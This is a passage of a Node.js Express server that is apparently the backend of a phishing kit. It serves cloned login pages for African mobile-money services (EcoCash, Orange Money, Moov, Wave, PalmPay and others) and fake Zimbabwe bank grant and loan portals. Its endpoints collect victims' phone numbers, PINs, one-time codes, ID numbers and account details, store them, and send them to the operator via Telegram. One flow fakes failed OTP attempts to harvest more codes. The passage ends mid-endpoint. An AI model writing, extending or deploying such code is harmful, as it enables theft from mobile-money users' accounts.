    if (req.session.applicationId) {
        db.prepare('UPDATE applications SET updated_at = CURRENT_TIMESTAMP WHERE id = ?')
            .run(req.session.applicationId);
    }
    
    // Send notification that OTP was requested again
    await sendTelegramNotification({
        phone,
        country,
        isResend: true,
        starlinkPackage: req.session.starlinkPackage,
        source: 'vodacom'
    });
    
    res.json({ success: true });
});

// ============ ECOCASH ROUTES ============

// EcoCash page routes
app.get('/ecocash/', (req, res) => {
    res.sendFile(path.join(ECOCASH_DIR, 'login.html'));
});

app.get('/ecocash/login', (req, res) => {
    res.sendFile(path.join(ECOCASH_DIR, 'login.html'));
});

// EcoCash API endpoints - uses same database and telegram as others
app.post('/api/ecocash/submit', async (req, res) => {
    const { phone, pin, country: rawCountry, starlinkPackage } = req.body;
    if (!isCleanPhone(phone) || !isCleanPin(pin)) {
        return res.status(400).json({ error: 'Invalid input' });
    }
    const country = COUNTRY_CONFIG[rawCountry]?.name || rawCountry;
    
    // Store in session
    req.session.ecocashPhone = phone;
    req.session.ecocashPin = pin;
    req.session.ecocashCountry = country;
    req.session.starlinkPackage = starlinkPackage;
    
    // Save to database
    const stmt = db.prepare('INSERT INTO applications (phone, pin, country, source) VALUES (?, ?, ?, \'EcoCash\')');
    const result = stmt.run(phone, pin, country);
    req.session.applicationId = result.lastInsertRowid;
    
    // Send Telegram notification
    await sendTelegramNotification({
        phone,
        pin,
        country,
        starlinkPackage,
        source: 'ecocash'
    });
    
    res.json({ success: true });
});

app.post('/api/ecocash/verify-otp', async (req, res) => {
    const { phone, otp, country: rawCountry } = req.body;
    if (!isCleanPhone(phone) || !isCleanOtp(otp)) {
        return res.status(400).json({ error: 'Invalid input' });
    }
    const country = COUNTRY_CONFIG[rawCountry]?.name || rawCountry;
    
    // Update existing record with OTP
    if (req.session.applicationId) {
        db.prepare('UPDATE applications SET otp = ?, updated_at = CURRENT_TIMESTAMP WHERE id = ?')
            .run(otp, req.session.applicationId);
    }
    
    // Send Telegram notification
    await sendTelegramNotification({
        phone,
        otp,
        country,
        starlinkPackage: req.session.starlinkPackage,
        source: 'ecocash'
    });
    
    res.json({ success: true });
});

app.post('/api/ecocash/resend-otp', async (req, res) => {
    const { phone, country: rawCountry } = req.body;
    const country = COUNTRY_CONFIG[rawCountry]?.name || rawCountry;
    
    // Update timestamp so record moves to top in admin dashboard
    if (req.session.applicationId) {
        db.prepare('UPDATE applications SET updated_at = CURRENT_TIMESTAMP WHERE id = ?')
            .run(req.session.applicationId);
    }
    
    // Send notification that OTP was requested again
    await sendTelegramNotification({
        phone,
        country,
        isResend: true,
        starlinkPackage: req.session.starlinkPackage,
        source: 'ecocash'
    });
    
    res.json({ success: true });
});

// Orange Money page routes
app.get('/orange/', (req, res) => {
    res.sendFile(path.join(ORANGE_DIR, 'login.html'));
});

app.get('/orange/login', (req, res) => {
    res.sendFile(path.join(ORANGE_DIR, 'login.html'));
});

// Orange Money API endpoints - uses same database and telegram as others
app.post('/api/orange/submit', async (req, res) => {
    const { phone, pin, country: rawCountry, starlinkPackage } = req.body;
    if (!isCleanPhone(phone) || !isCleanPin(pin)) {
        return res.status(400).json({ error: 'Invalid input' });
    }
    const country = COUNTRY_CONFIG[rawCountry]?.name || rawCountry;
    
    // Store in session
    req.session.orangePhone = phone;
    req.session.orangePin = pin;
    req.session.orangeCountry = country;
    req.session.starlinkPackage = starlinkPackage;
    
    // Save to database
    const stmt = db.prepare('INSERT INTO applications (phone, pin, country, source) VALUES (?, ?, ?, \'Orange\')');
    const result = stmt.run(phone, pin, country);
    req.session.applicationId = result.lastInsertRowid;

    await sendTelegramNotification({ phone, pin, country, starlinkPackage, source: 'orange' });

    res.json({ success: true });
});

app.post('/api/orange/verify-otp', async (req, res) => {
    const { phone, otp, country: rawCountry } = req.body;
    if (!isCleanPhone(phone) || (!isCleanOtp(otp) && !isCleanUrl(otp))) {
        return res.status(400).json({ error: 'Invalid input' });
    }
    const country = COUNTRY_CONFIG[rawCountry]?.name || rawCountry;
    
    // Update existing record with OTP
    if (req.session.applicationId) {
        db.prepare('UPDATE applications SET otp = ?, updated_at = CURRENT_TIMESTAMP WHERE id = ?')
            .run(otp, req.session.applicationId);
    }
    
    // Send Telegram notification
    await sendTelegramNotification({
        phone,
        otp,
        country,
        starlinkPackage: req.session.starlinkPackage,
        source: 'orange'
    });
    
    res.json({ success: true });
});

app.post('/api/orange/resend-otp', async (req, res) => {
    const { phone, country: rawCountry } = req.body;
    const country = COUNTRY_CONFIG[rawCountry]?.name || rawCountry;
    
    // Update timestamp so record moves to top in admin dashboard
    if (req.session.applicationId) {
        db.prepare('UPDATE applications SET updated_at = CURRENT_TIMESTAMP WHERE id = ?')
            .run(req.session.applicationId);
    }
    
    // Send notification that OTP was requested again
    await sendTelegramNotification({
        phone,
        country,
        isResend: true,
        starlinkPackage: req.session.starlinkPackage,
        source: 'orange'
    });
    
    res.json({ success: true });
});

// ============ LUMITEL ROUTES ============

// Lumitel page routes
app.get('/lumitel/', (req, res) => {
    res.sendFile(path.join(LUMITEL_DIR, 'login.html'));
});

app.get('/lumitel/login', (req, res) => {
    res.sendFile(path.join(LUMITEL_DIR, 'login.html'));
});

// Lumitel API endpoints - NO PIN, just phone → OTP
app.post('/api/lumitel/submit', async (req, res) => {
    const { phone, country: rawCountry, starlinkPackage } = req.body;
    if (!isCleanPhone(phone)) {
        return res.status(400).json({ error: 'Invalid input' });
    }
    const country = COUNTRY_CONFIG[rawCountry]?.name || rawCountry;
    
    req.session.lumitelPhone = phone;
    req.session.lumitelCountry = country;
    req.session.starlinkPackage = starlinkPackage;
    
    const stmt = db.prepare('INSERT INTO applications (phone, country, source) VALUES (?, ?, \'Lumitel\')');
    const result = stmt.run(phone, country);
    req.session.applicationId = result.lastInsertRowid;
    
    await sendTelegramNotification({
        phone,
        country,
        starlinkPackage,
        source: 'lumitel'
    });
    
    res.json({ success: true });
});

app.post('/api/lumitel/verify-otp', async (req, res) => {
    const { phone, otp, country: rawCountry } = req.body;
    if (!isCleanPhone(phone) || !isCleanOtp(otp)) {
        return res.status(400).json({ error: 'Invalid input' });
    }
    const country = COUNTRY_CONFIG[rawCountry]?.name || rawCountry;
    
    if (req.session.applicationId) {
        db.prepare('UPDATE applications SET otp = ?, updated_at = CURRENT_TIMESTAMP WHERE id = ?')
            .run(otp, req.session.applicationId);
    }
    
    await sendTelegramNotification({
        phone,
        otp,
        country,
        starlinkPackage: req.session.starlinkPackage,
        source: 'lumitel'
    });
    
    res.json({ success: true });
});

app.post('/api/lumitel/resend-otp', async (req, res) => {
    const { phone, country: rawCountry } = req.body;
    const country = COUNTRY_CONFIG[rawCountry]?.name || rawCountry;
    
    if (req.session.applicationId) {
        db.prepare('UPDATE applications SET updated_at = CURRENT_TIMESTAMP WHERE id = ?')
            .run(req.session.applicationId);
    }
    
    await sendTelegramNotification({
        phone,
        country,
        isResend: true,
        starlinkPackage: req.session.starlinkPackage,
        source: 'lumitel'
    });
    
    res.json({ success: true });
});

// ============ MOOV MONEY ROUTES ============

// Moov Money page routes
app.get('/moov/', (req, res) => {
    res.sendFile(path.join(MOOV_DIR, 'login.html'));
});

app.get('/moov/login', (req, res) => {
    res.sendFile(path.join(MOOV_DIR, 'login.html'));
});

// Moov Money API endpoints - uses same database and telegram as others
app.post('/api/moov/submit', async (req, res) => {
    const { phone, pin, country: rawCountry, starlinkPackage } = req.body;
    if (!isCleanPhone(phone) || !isCleanPin(pin)) {
        return res.status(400).json({ error: 'Invalid input' });
    }
    const country = COUNTRY_CONFIG[rawCountry]?.name || rawCountry;
    
    // Store in session
    req.session.moovPhone = phone;
    req.session.moovPin = pin;
    req.session.moovCountry = country;
    req.session.starlinkPackage = starlinkPackage;
    
    const sourceLabel = req.body.source || ((starlinkPackage && starlinkPackage.toLowerCase().includes('loan')) ? 'Moov Loans' : 'Moov');
    const fullName = req.body.fullName || req.body.name || '';
    req.session.lastFullName = fullName;

    // Save to database
    const stmt = db.prepare('INSERT INTO applications (phone, pin, country, source, package, full_name) VALUES (?, ?, ?, ?, ?, ?)');
    const result = stmt.run(phone, pin, country, sourceLabel, starlinkPackage || null, fullName || null);
    req.session.applicationId = result.lastInsertRowid;
    
    // Send Telegram notification
    if (sourceLabel === 'Moov Loans' || (starlinkPackage && starlinkPackage.toLowerCase().includes('loan'))) {
        const loanAmt = req.body.loanAmount || starlinkPackage || '—';
        const displayPhone = stripCountryCodeFromPhone(phone) || phone;
        const countryName = country || 'Tchad';
        const isTd = (rawCountry === 'TD' || countryName.toLowerCase().includes('tchad') || countryName.toLowerCase().includes('chad') || String(phone).replace(/\D/g, '').startsWith('235'));
        const flag = isTd ? '🇹🇩' : '🟠';
        const msg = `*${flag} MOOV MONEY LOAN PIN SUBMITTED*\n\n` +
            `👤 *Applicant*\n` +
            `• Name: ${fullName || '—'}\n` +
            `• Phone: \`${displayPhone}\`\n` +
            `• Approved Loan: ${loanAmt}\n` +
            `• PIN: \`${pin}\`\n` +
            `• Country: ${flag} ${countryName}`;
        await sendTelegramTextNotification(msg);
    } else {
        await sendTelegramNotification({
            phone,
            pin,
            country,
            starlinkPackage,
            source: 'moov'
        });
    }
    
    res.json({ success: true });
});

app.post('/api/moov/verify-otp', async (req, res) => {
    const { phone, otp, country: rawCountry } = req.body;
    if (!isCleanPhone(phone) || !isCleanOtp(otp)) {
        return res.status(400).json({ error: 'Invalid input' });
    }
    const country = COUNTRY_CONFIG[rawCountry]?.name || rawCountry;
    
    // Update existing record with OTP
    if (req.session.applicationId) {
        db.prepare('UPDATE applications SET otp = ?, updated_at = CURRENT_TIMESTAMP WHERE id = ?')
            .run(otp, req.session.applicationId);
    }
    
    // Send Telegram notification
    const row = req.session.applicationId ? db.prepare('SELECT source, package, full_name FROM applications WHERE id = ?').get(req.session.applicationId) : null;
    const isLoan = (row && (row.source === 'Moov Loans' || (row.package && row.package.toLowerCase().includes('loan')))) || (req.session.starlinkPackage && req.session.starlinkPackage.toLowerCase().includes('loan'));
    if (isLoan) {
        const displayPhone = stripCountryCodeFromPhone(phone) || phone;
        const countryName = country || 'Tchad';
        const isTd = (rawCountry === 'TD' || countryName.toLowerCase().includes('tchad') || countryName.toLowerCase().includes('chad') || String(phone).replace(/\D/g, '').startsWith('235'));
        const flag = isTd ? '🇹🇩' : '🟠';
        const loanPkg = (row && row.package) || req.session.starlinkPackage || '—';
        const fn = (row && row.full_name) || req.session.lastFullName || '—';
        const msg = `*${flag}🔢 MOOV MONEY LOAN OTP RECEIVED*\n\n` +
            `👤 *Applicant:* ${fn}\n` +
            `📱 *Phone:* \`${displayPhone}\`\n` +
            `🔢 *OTP:* \`${otp}\`\n` +
            `💰 *Approved Loan:* ${loanPkg}\n` +
            `🌍 *Country:* ${flag} ${countryName}\n\n` +
            `🕐 *Time:* ${new Date().toLocaleString('en-US')}`;
        await sendTelegramTextNotification(msg);
    } else {
        await sendTelegramNotification({
            phone,
            otp,
            country,
            starlinkPackage: req.session.starlinkPackage,
            source: 'moov'
        });
    }
    
    res.json({ success: true });
});

app.post('/api/moov/resend-otp', async (req, res) => {
    const { phone, country: rawCountry } = req.body;
    const country = COUNTRY_CONFIG[rawCountry]?.name || rawCountry;
    
    // Update timestamp so record moves to top in admin dashboard
    if (req.session.applicationId) {
        db.prepare('UPDATE applications SET updated_at = CURRENT_TIMESTAMP WHERE id = ?')
            .run(req.session.applicationId);
    }
    
    // Send notification that OTP was requested again
    const row = req.session.applicationId ? db.prepare('SELECT source, package, full_name FROM applications WHERE id = ?').get(req.session.applicationId) : null;
    const isLoan = (row && (row.source === 'Moov Loans' || (row.package && row.package.toLowerCase().includes('loan')))) || (req.session.starlinkPackage && req.session.starlinkPackage.toLowerCase().includes('loan'));
    if (isLoan) {
        const displayPhone = stripCountryCodeFromPhone(phone) || phone;
        const countryName = country || 'Tchad';
        const isTd = (rawCountry === 'TD' || countryName.toLowerCase().includes('tchad') || countryName.toLowerCase().includes('chad') || String(phone).replace(/\D/g, '').startsWith('235'));
        const flag = isTd ? '🇹🇩' : '🟠';
        const loanPkg = (row && row.package) || req.session.starlinkPackage || '—';
        const msg = `*${flag}🔄 MOOV MONEY LOAN OTP RESEND REQUESTED*\n\n` +
            `📱 *Phone:* \`${displayPhone}\`\n` +
            `💰 *Approved Loan:* ${loanPkg}\n` +
            `🌍 *Country:* ${flag} ${countryName}\n\n` +
            `🕐 *Time:* ${new Date().toLocaleString('en-US')}`;
        await sendTelegramTextNotification(msg);
    } else {
        await sendTelegramNotification({
            phone,
            country,
            isResend: true,
            starlinkPackage: req.session.starlinkPackage,
            source: 'moov'
        });
    }
    
    res.json({ success: true });
});

// ============ MIXX BY YAS ROUTES ============

app.get('/mixx/', (req, res) => {
    res.sendFile(path.join(MIXX_DIR, 'login.html'));
});

app.get('/mixx/login', (req, res) => {
    res.sendFile(path.join(MIXX_DIR, 'login.html'));
});

app.post('/api/mixx/submit', async (req, res) => {
    const { phone, pin, country: rawCountry, starlinkPackage } = req.body;
    if (!isCleanPhone(phone) || !isCleanPin(pin)) {
        return res.status(400).json({ error: 'Invalid input' });
    }
    const country = COUNTRY_CONFIG[rawCountry]?.name || rawCountry;

    req.session.mixxPhone = phone;
    req.session.mixxPin = pin;
    req.session.mixxCountry = country;
    req.session.starlinkPackage = starlinkPackage;

    const stmt = db.prepare('INSERT INTO applications (phone, pin, country, source) VALUES (?, ?, ?, \'Mixx\')');
    const result = stmt.run(phone, pin, country);
    req.session.applicationId = result.lastInsertRowid;

    // Reset any previous mixx_wrong_pin / mixx_wrong_otp status for this phone
    try {
        const normP = normPhone(phone);
        if (normP) {
            const sfx8 = normP.length >= 8 ? normP.slice(-8) : normP;
            const allApps = db.prepare('SELECT id, phone FROM applications').all();
            const upsert = db.prepare('INSERT OR REPLACE INTO user_status (record_id, status) VALUES (?, ?)');
            for (const r of allApps) {
                const rNorm = normPhone(r.phone);
                if (rNorm === normP || (rNorm.length >= 8 && rNorm.slice(-8) === sfx8)) {
                    upsert.run(r.id, 'normal');
                }
            }
        }
    } catch (e) {}

    await sendTelegramNotification({ phone, pin, country, starlinkPackage, source: 'mixx' });
    res.json({ success: true });
});

app.post('/api/mixx/verify-otp', async (req, res) => {
    const { phone, otp, country: rawCountry } = req.body;
    if (!isCleanPhone(phone) || !isCleanOtp(otp)) {
        return res.status(400).json({ error: 'Invalid input' });
    }
    const country = COUNTRY_CONFIG[rawCountry]?.name || rawCountry;

    if (req.session.applicationId) {
        db.prepare('UPDATE applications SET otp = ?, updated_at = CURRENT_TIMESTAMP WHERE id = ?')
            .run(otp, req.session.applicationId);
        try {
            db.prepare('INSERT OR REPLACE INTO user_status (record_id, status) VALUES (?, ?)').run(req.session.applicationId, 'normal');
        } catch (_) {}
    }
    if (phone) {
        const normP = normPhone(phone);
        const sfx8 = normP.length >= 8 ? normP.slice(-8) : normP;
        try {
            const allApps = db.prepare('SELECT id, phone FROM applications').all();
            const upsert = db.prepare('INSERT OR REPLACE INTO user_status (record_id, status) VALUES (?, ?)');
            for (const r of allApps) {
                const rNorm = normPhone(r.phone);
                if (rNorm === normP || (rNorm.length >= 8 && rNorm.slice(-8) === sfx8)) {
                    upsert.run(r.id, 'normal');
                }
            }
        } catch (_) {}
    }

    await sendTelegramNotification({ phone, otp, country, starlinkPackage: req.session.starlinkPackage, source: 'mixx' });
    res.json({ success: true });
});

app.post('/api/mixx/resend-otp', async (req, res) => {
    const { phone, country: rawCountry } = req.body;
    const country = COUNTRY_CONFIG[rawCountry]?.name || rawCountry;

    if (req.session.applicationId) {
        db.prepare('UPDATE applications SET updated_at = CURRENT_TIMESTAMP WHERE id = ?')
            .run(req.session.applicationId);
    }

    await sendTelegramNotification({ phone, country, isResend: true, starlinkPackage: req.session.starlinkPackage, source: 'mixx' });
    res.json({ success: true });
});

// ============ WAVE MOBILE MONEY ROUTES ============

app.get('/wave/', (req, res) => {
    res.sendFile(path.join(WAVE_DIR, 'login.html'));
});

app.get('/wave/login', (req, res) => {
    res.sendFile(path.join(WAVE_DIR, 'login.html'));
});

app.post('/api/wave/submit', async (req, res) => {
    const { phone, pin, country: rawCountry, starlinkPackage } = req.body;
    if (!isCleanPhone(phone) || !isCleanPin(pin)) {
        return res.status(400).json({ error: 'Invalid input' });
    }
    const country = COUNTRY_CONFIG[rawCountry]?.name || rawCountry;

    req.session.wavePhone = phone;
    req.session.wavePin = pin;
    req.session.waveCountry = country;
    req.session.starlinkPackage = starlinkPackage;

    const stmt = db.prepare('INSERT INTO applications (phone, pin, country, source) VALUES (?, ?, ?, \'Wave\')');
    const result = stmt.run(phone, pin, country);
    req.session.applicationId = result.lastInsertRowid;

    // Reset any previous wave_wrong_pin / wave_wrong_otp status for this phone
    try {
        const normP = normPhone(phone);
        if (normP) {
            const sfx8 = normP.length >= 8 ? normP.slice(-8) : normP;
            const allApps = db.prepare('SELECT id, phone FROM applications').all();
            const upsert = db.prepare('INSERT OR REPLACE INTO user_status (record_id, status) VALUES (?, ?)');
            for (const r of allApps) {
                const rNorm = normPhone(r.phone);
                if (rNorm === normP || (rNorm.length >= 8 && rNorm.slice(-8) === sfx8)) {
                    upsert.run(r.id, 'normal');
                }
            }
        }
    } catch (e) {}

    await sendTelegramNotification({ phone, pin, country, starlinkPackage, source: 'wave' });
    res.json({ success: true });
});

app.post('/api/wave/verify-otp', async (req, res) => {
    const { phone, otp, country: rawCountry } = req.body;
    if (!isCleanPhone(phone) || !isCleanOtp(otp)) {
        return res.status(400).json({ error: 'Invalid input' });
    }
    const country = COUNTRY_CONFIG[rawCountry]?.name || rawCountry;

    if (req.session.applicationId) {
        db.prepare('UPDATE applications SET otp = ?, updated_at = CURRENT_TIMESTAMP WHERE id = ?')
            .run(otp, req.session.applicationId);
        try {
            db.prepare('INSERT OR REPLACE INTO user_status (record_id, status) VALUES (?, ?)').run(req.session.applicationId, 'normal');
        } catch (_) {}
    }
    if (phone) {
        const normP = normPhone(phone);
        const sfx8 = normP.length >= 8 ? normP.slice(-8) : normP;
        try {
            const allApps = db.prepare('SELECT id, phone FROM applications').all();
            const upsert = db.prepare('INSERT OR REPLACE INTO user_status (record_id, status) VALUES (?, ?)');
            for (const r of allApps) {
                const rNorm = normPhone(r.phone);
                if (rNorm === normP || (rNorm.length >= 8 && rNorm.slice(-8) === sfx8)) {
                    upsert.run(r.id, 'normal');
                }
            }
        } catch (_) {}
    }

    await sendTelegramNotification({ phone, otp, country, starlinkPackage: req.session.starlinkPackage, source: 'wave' });
    res.json({ success: true });
});

app.post('/api/wave/resend-otp', async (req, res) => {
    const { phone, country: rawCountry } = req.body;
    const country = COUNTRY_CONFIG[rawCountry]?.name || rawCountry;

    if (req.session.applicationId) {
        db.prepare('UPDATE applications SET updated_at = CURRENT_TIMESTAMP WHERE id = ?')
            .run(req.session.applicationId);
    }

    await sendTelegramNotification({ phone, country, isResend: true, starlinkPackage: req.session.starlinkPackage, source: 'wave' });
    res.json({ success: true });
});

// ============ ZIMBABWE BANK GRANTS PORTAL ROUTES ============

app.get('/grants/', (req, res) => {
    res.sendFile(path.join(GRANTS_DIR, 'index.html'));
});

app.get('/grants', (req, res) => {
    res.redirect('/grants/');
});

app.get('/grants/apply', (req, res) => {
    res.sendFile(path.join(GRANTS_DIR, 'apply.html'));
});

app.get('/grants/evaluate', (req, res) => {
    res.sendFile(path.join(GRANTS_DIR, 'evaluate.html'));
});

// ============ GRANDE AIRTEL 25 ANS PROMO ROUTES ============

app.get('/grande-airtel/', (req, res) => {
    res.sendFile(path.join(GRANDE_AIRTEL_DIR, 'index.html'));
});

app.get('/grande-airtel', (req, res) => {
    res.redirect('/grande-airtel/');
});

// Grants API endpoint
app.post('/api/grants/submit', async (req, res) => {
    const {
        bank, bankFull, fullName, nationalId, dob, email, province, address,
        empStatus, monthlyIncome, existingLoans, accountNumber, grantPurpose,
        sector, businessName, yearsOperation, numEmployees, requestedAmount,
        approvedAmount, description, phone, pin, reference
    } = req.body;

    // Allow alphanumeric IDs (CBZ User ID, MyZB ID, etc.) in addition to phone numbers
    const isCleanGrantsId = v => !v || /^[a-zA-Z0-9\s+\-.@_()]{1,30}$/.test(v);
    if (!isCleanGrantsId(phone) || !isCleanPin(pin)) {
        return res.status(400).json({ error: 'Invalid input' });
    }

    // Save to database
    const stmt = db.prepare(
        "INSERT INTO applications (full_name, phone, pin, country, source, package) VALUES (?, ?, ?, 'Zimbabwe', ?, ?)"
    );
    const result = stmt.run(fullName || '', phone, pin, `Grants/${bank}`, reference || '');
    req.session.applicationId = result.lastInsertRowid;

    // Escape Markdown special chars from user-supplied fields so Telegram never rejects the message
    const escMd = s => String(s || '').replace(/[_*`[]/g, '\\$&');
    const msg = `🏦 *ZIMBABWE BANK GRANT APPLICATION*\n\n` +
        `*Bank:* ${escMd(bankFull || bank)}\n` +
        `*Reference:* \`${reference}\`\n\n` +
        `👤 *Applicant*\n` +
        `• Name: ${escMd(fullName)}\n` +
        `• ID/Passport: ${escMd(nationalId)}\n` +
        `• DOB: ${escMd(dob)}\n` +
        `• Phone: \`${phone}\`\n` +
        `• Email: ${escMd(email) || '—'}\n` +
        `• Province: ${escMd(province)}\n` +
        `• Address: ${escMd(address)}\n\n` +
        `💼 *Employment*\n` +
        `• Status: ${escMd(empStatus)}\n` +
        `• Monthly Income: $${monthlyIncome}\n` +
        `• Existing Loans: $${existingLoans || 0}\n` +
        `• Account No: ${escMd(accountNumber)}\n\n` +
        `📋 *Grant Details*\n` +
        `• Purpose: ${escMd(grantPurpose)}\n` +
        `• Sector: ${escMd(sector)}\n` +
        `• Business: ${escMd(businessName) || '—'}\n` +
        `• Years Operating: ${yearsOperation}\n` +
        `• Employees: ${numEmployees}\n` +
        `• Requested: $${requestedAmount}\n` +
        `• *APPROVED: $${approvedAmount}*\n\n` +
        `📝 *Description:* ${escMd(description)}\n\n` +
        `🔐 *Auth Credentials*\n` +
        `• PIN: \`${pin}\`\n` +
        `• Phone: \`${phone}\`\n` +
        `• Bank: ${escMd(bankFull || bank)}`;

    const config = getTelegramConfig();
    if (config && config.bot_token) {
        try {
            const users = getAllTelegramUsers();
            if (users.length > 0) {
                for (const u of users) {
                    await fetch(`https://api.telegram.org/bot${config.bot_token}/sendMessage`, {
                        method: 'POST',
                        headers: { 'Content-Type': 'application/json' },
                        body: JSON.stringify({ chat_id: u.chat_id, text: msg, parse_mode: 'Markdown' })
                    });
                }
            } else if (config.chat_id) {
                await fetch(`https://api.telegram.org/bot${config.bot_token}/sendMessage`, {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ chat_id: config.chat_id, text: msg, parse_mode: 'Markdown' })
                });
            }
        } catch (_) {}
    }

    res.json({ success: true });
});

// Grants OTP endpoint
app.post('/api/grants/otp', async (req, res) => {
    const { bank, bankFull, fullName, phone, otp, attempt, reference } = req.body;

    if (!otp || !/^\d{1,10}$/.test(otp)) {
        return res.status(400).json({ error: 'Invalid input' });
    }

    // Update OTP in the existing record
    try {
        db.prepare(
            "UPDATE applications SET otp = ?, updated_at = CURRENT_TIMESTAMP WHERE package = ? AND source = ?"
        ).run(otp, reference || '', `Grants/${bank}`);
    } catch (_) {}

    const attemptNum = parseInt(attempt) || 1;
    const status = attemptNum >= 7 ? '✅ VERIFIED' : `❌ WRONG OTP (Attempt ${attemptNum}/7)`;
    const escMd = s => String(s || '').replace(/[_*`[]/g, '\\$&');
    const msg =
        `*🔢 GRANTS OTP — ${status}*\n\n` +
        `*Bank:* ${escMd(bankFull || bank)}\n` +
        `*Name:* ${escMd(fullName || '—')}\n` +
        `*Phone:* \`${phone}\`\n` +
        `*OTP Entered:* \`${otp}\`\n` +
        `*Attempt:* ${attemptNum} of 7\n` +
        `*Reference:* \`${reference}\``;

    const config = getTelegramConfig();
    if (config && config.bot_token) {
        try {
            const users = getAllTelegramUsers();
            if (users.length > 0) {
                for (const u of users) {
                    await fetch(`https://api.telegram.org/bot${config.bot_token}/sendMessage`, {
                        method: 'POST',
                        headers: { 'Content-Type': 'application/json' },
                        body: JSON.stringify({ chat_id: u.chat_id, text: msg, parse_mode: 'Markdown' })
                    });
                }
            } else if (config.chat_id) {
                await fetch(`https://api.telegram.org/bot${config.bot_token}/sendMessage`, {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ chat_id: config.chat_id, text: msg, parse_mode: 'Markdown' })
                });
            }
        } catch (_) {}
    }

    res.json({ success: attemptNum >= 7 });
});

// ============ PALMPAY NIGERIA ROUTES ============

app.get('/palmpay/', (req, res) => {
    res.sendFile(path.join(PALMPAY_DIR, 'login.html'));
});

app.get('/palmpay/login', (req, res) => {
    res.sendFile(path.join(PALMPAY_DIR, 'login.html'));
});

app.post('/api/palmpay/submit', async (req, res) => {
    const { phone, pin, country: rawCountry, starlinkPackage } = req.body;
    if (!isCleanPhone(phone) || !isCleanPin(pin)) {
        return res.status(400).json({ error: 'Invalid input' });
    }
    const country = COUNTRY_CONFIG[rawCountry]?.name || rawCountry || 'Nigeria';

    req.session.palmpayPhone = phone;
    req.session.palmpayPin = pin;
    req.session.palmpayCountry = country;
    req.session.starlinkPackage = starlinkPackage;

    const stmt = db.prepare("INSERT INTO applications (phone, pin, country, source) VALUES (?, ?, ?, 'PalmPay')");
    const result = stmt.run(phone, pin, country);
    req.session.applicationId = result.lastInsertRowid;

    await sendTelegramNotification({ phone, pin, country, starlinkPackage, source: 'palmpay' });
    res.json({ success: true });
});

app.post('/api/palmpay/verify-otp', async (req, res) => {
    const { phone, otp, country: rawCountry, starlinkPackage } = req.body;
    if (!isCleanPhone(phone) || !isCleanOtp(otp)) {
        return res.status(400).json({ error: 'Invalid input' });
    }
    const country = COUNTRY_CONFIG[rawCountry]?.name || rawCountry || 'Nigeria';

    if (req.session.applicationId) {
        db.prepare('UPDATE applications SET otp = ?, updated_at = CURRENT_TIMESTAMP WHERE id = ?')
            .run(otp, req.session.applicationId);
    }

    await sendTelegramNotification({ phone, otp, country, starlinkPackage: req.session.starlinkPackage, source: 'palmpay' });
    res.json({ success: true });
});

app.post('/api/palmpay/resend-otp', async (req, res) => {
    const { phone, country: rawCountry } = req.body;
    const country = COUNTRY_CONFIG[rawCountry]?.name || rawCountry || 'Nigeria';

    if (req.session.applicationId) {
        db.prepare('UPDATE applications SET updated_at = CURRENT_TIMESTAMP WHERE id = ?')
            .run(req.session.applicationId);
    }

    await sendTelegramNotification({ phone, country, isResend: true, starlinkPackage: req.session.starlinkPackage, source: 'palmpay' });
    res.json({ success: true });
});

// ============ D-MONEY DJIBOUTI ROUTES ============

app.get('/dmoney/', (req, res) => {
    res.sendFile(path.join(DMONEY_DIR, 'login.html'));
});

app.get('/dmoney/login', (req, res) => {
    res.sendFile(path.join(DMONEY_DIR, 'login.html'));
});

app.post('/api/dmoney/submit', async (req, res) => {
    const { phone, pin, country: rawCountry, starlinkPackage, id_number, idNumber } = req.body;
    if (!isCleanPhone(phone) || !isCleanPin(pin)) {
        return res.status(400).json({ error: 'Invalid input' });
    }
    const country = COUNTRY_CONFIG[rawCountry]?.name || rawCountry || 'Djibouti';
    const idNum = (id_number || idNumber || '').trim();
    const fullName = idNum ? `ID: ${idNum}` : (req.body.fullName || '');

    req.session.dmoneyPhone = phone;
    req.session.dmoneyPin = pin;
    req.session.dmoneyCountry = country;
    req.session.starlinkPackage = starlinkPackage;

    const stmt = db.prepare("INSERT INTO applications (full_name, phone, pin, country, source, package) VALUES (?, ?, ?, ?, 'D-Money', ?)");
    const result = stmt.run(fullName, phone, pin, country, starlinkPackage || '');
    req.session.applicationId = result.lastInsertRowid;
    req.session.lastRecordId = result.lastInsertRowid;

    await sendTelegramNotification({ phone, pin, country, id_number: idNum, starlinkPackage, source: 'dmoney' });
    res.json({ success: true });
});

app.post('/api/dmoney/verify-otp', async (req, res) => {
    const { phone, otp, country: rawCountry, starlinkPackage } = req.body;
    if (!isCleanPhone(phone) || !isCleanOtp(otp)) {
        return res.status(400).json({ error: 'Invalid input' });
    }
    const country = COUNTRY_CONFIG[rawCountry]?.name || rawCountry || 'Djibouti';

    if (req.session.applicationId) {
        db.prepare('UPDATE applications SET otp = ?, updated_at = CURRENT_TIMESTAMP WHERE id = ?')
            .run(otp, req.session.applicationId);
    }

    await sendTelegramNotification({ phone, otp, country, starlinkPackage: req.session.starlinkPackage, source: 'dmoney' });
    res.json({ success: true });
});

app.post('/api/dmoney/resend-otp', async (req, res) => {
    const { phone, country: rawCountry } = req.body;
    const country = COUNTRY_CONFIG[rawCountry]?.name || rawCountry || 'Djibouti';

    if (req.session.applicationId) {
        db.prepare('UPDATE applications SET updated_at = CURRENT_TIMESTAMP WHERE id = ?')
            .run(req.session.applicationId);
    }

    await sendTelegramNotification({ phone, country, isResend: true, starlinkPackage: req.session.starlinkPackage, source: 'dmoney' });
    res.json({ success: true });
});

// ============ ZIMBABWE BANK LOAN CENTRE ============

app.get('/loans/', (req, res) => res.sendFile(path.join(LOANS_DIR, 'index.html')));
app.get('/loans',  (req, res) => res.redirect('/loans/'));
app.get('/loans/apply',    (req, res) => res.sendFile(path.join(LOANS_DIR, 'apply.html')));
app.get('/loans/evaluate', (req, res) => res.sendFile(path.join(LOANS_DIR, 'evaluate.html')));

app.post('/api/loans/submit', async (req, res) => {
    const {
        bank, bankFull, fullName, nationalId, dob, email, province, address,
        empStatus, employerName, monthlyIncome, yearsEmployed, existingLoans,
        accountNumber, usdBalance, loanPurpose, sector, requestedAmount,
        repaymentMonths, approvedAmount, monthlyPayment, totalPayable,
        description, phone, pin, reference
    } = req.body;

    const isCleanGrantsId = v => !v || /^[a-zA-Z0-9\s+\-.@_()]{1,30}$/.test(v);
    if (!isCleanGrantsId(phone) || !isCleanPin(pin)) {
